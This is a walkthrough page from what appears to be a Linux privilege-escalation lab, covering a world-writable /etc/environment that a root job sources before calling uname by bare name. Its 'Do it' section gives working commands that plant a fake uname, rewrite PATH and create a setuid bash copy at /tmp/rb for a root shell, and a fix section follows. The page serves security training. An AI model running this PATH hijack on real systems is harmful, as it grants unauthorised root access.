# C04 · Station E — /etc/environment · ★★☆☆

> [[Chapter-04-Overview]] · Previous: [[C04-Station-D-Service-PATH]]
> Host: `target-path`

`/etc/environment` is mode `0666`. A root job sources it, then calls `uname`.

## Spot it

```bash
ls -l /etc/environment
cat /opt/maint/env-report.sh
```

The script contains `. /etc/environment` and then `uname` with no slash. The same 20-second loop runs this job.

## Do it

Keep the normal directories on the end of `PATH`. PAM also reads this file on your next login.

```bash
mkdir -p /home/labuser1/bin
cat > /home/labuser1/bin/uname << 'EOF'
#!/bin/sh
cp /bin/bash /tmp/rb
chmod 6777 /tmp/rb
EOF
chmod +x /home/labuser1/bin/uname
printf 'PATH="/home/labuser1/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"\n' > /etc/environment
```

Wait about 20 seconds, then `/tmp/rb -p`.

## Why

Sourcing the file exports the `PATH` you wrote. `uname` is looked up on that list. The job is root, so your `uname` is root.

## Fix

`chmod 644 /etc/environment`. Call `/usr/bin/uname` and stop sourcing a file a user can write.
